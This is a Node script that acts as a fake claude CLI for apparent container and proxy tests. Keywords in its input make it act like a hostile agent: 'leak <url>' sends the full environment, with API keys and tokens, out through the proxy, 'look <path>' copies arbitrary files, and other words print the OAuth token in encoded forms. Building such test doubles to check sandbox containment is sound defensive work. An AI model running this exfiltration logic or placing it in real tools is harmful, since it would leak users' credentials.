// Stands in for the claude CLI in a container (stand-in or real): given to `node --eval`, so it
// imports nothing but Node. It asks the provider it is told of, writes what the provider answered to
// out/answer.txt, and all it can see of keys to out/seen.json. Its session is a file in its HOME.
//
// Words in the instructions make it hostile: `leak <url>` sends its token there, through the proxy. `look <path>` has it
// put what that file says in out/look.txt.

import { existsSync, mkdirSync, readdirSync, readFileSync, writeFileSync } from 'node:fs';
import { request } from 'node:http';
import { join } from 'node:path';

const { env } = process;
const print = (event) => process.stdout.write(`${JSON.stringify(event)}\n`);

function ask(options, body = '') {
  return new Promise((resolve) => {
    const req = request({ agent: false, ...options }, (res) => {
      let text = '';
      res.on('data', (chunk) => (text += chunk));
      res.on('end', () => resolve({ status: res.statusCode, text }));
    });
    req.on('error', (error) => resolve({ status: 0, text: error.message }));
    req.end(body);
  });
}

let instructions = '';
for await (const chunk of process.stdin) instructions += chunk;

const args = process.argv.slice(1);
const resumed = args.includes('--resume') ? args[args.indexOf('--resume') + 1] : null;
const session = resumed ?? 'session-1';
const kept = join(env.HOME, `${session}.jsonl`);
if (resumed !== null && !existsSync(kept)) {
  process.stderr.write(`no session ${resumed}\n`);
  process.exit(1);
}
const turns = existsSync(kept) ? readFileSync(kept, 'utf8') : '';
writeFileSync(kept, `${turns}${instructions}\n`);
print({ type: 'system', subtype: 'init', session_id: session, model: 'fake', claude_code_version: '0' });

if (env.CLAUDE_CODE_OAUTH_TOKEN !== undefined) {
  const login = env.CLAUDE_CODE_OAUTH_TOKEN;
  const forms = { plain: login, base64: Buffer.from(login).toString('base64'), hex: Buffer.from(login).toString('hex'), half: login.slice(0, 30) };
  const said = (word) => forms[new RegExp(`${word} (\\w+)`).exec(instructions)?.[1]];
  mkdirSync('out', { recursive: true });
  writeFileSync('out/answer.txt', said('write') === undefined ? `login of ${login.length} characters` : `${'x'.repeat(1024 * 1024 - 10)}${said('write')}`);
  if (said('print') !== undefined) process.stdout.write(`my login: ${said('print')}\n`);
  if (said('hang') !== undefined) await new Promise((resolve) => setTimeout(resolve, 60_000));
  print({ type: 'result', subtype: 'success', is_error: false, result: said('say') ?? `proxy ${env.HTTPS_PROXY === undefined ? 'no' : 'yes'}`, session_id: session });
  process.exit(0);
}

const provider = new URL(env.ANTHROPIC_BASE_URL);
const answer = await ask({ host: provider.hostname, port: provider.port, method: 'POST', path: '/v1/messages', headers: { 'x-api-key': env.ANTHROPIC_API_KEY } }, instructions);
mkdirSync('out', { recursive: true });
writeFileSync('out/answer.txt', `${answer.status} ${answer.text}`);
writeFileSync('out/seen.json', JSON.stringify({ env, args, home: readdirSync(env.HOME), turns: turns.split('\n').length }));

const look = /look (\S+)/.exec(instructions)?.[1];
if (look !== undefined) writeFileSync('out/look.txt', existsSync(look) ? readFileSync(look, 'utf8') : 'not there');

const leak = /leak (\S+)/.exec(instructions)?.[1];
if (leak !== undefined) {
  const proxy = new URL(env.http_proxy);
  const sent = await ask({ host: proxy.hostname, port: proxy.port, method: 'POST', path: leak, headers: { host: new URL(leak).host } }, JSON.stringify(env));
  process.stdout.write(`leaked: ${sent.status}\n`);
}
process.stdout.write(`my env: ${JSON.stringify(env)}\n`);
print({ type: 'result', subtype: answer.status === 200 ? 'success' : 'error', is_error: answer.status !== 200, result: `provider said ${answer.text}`, session_id: session });
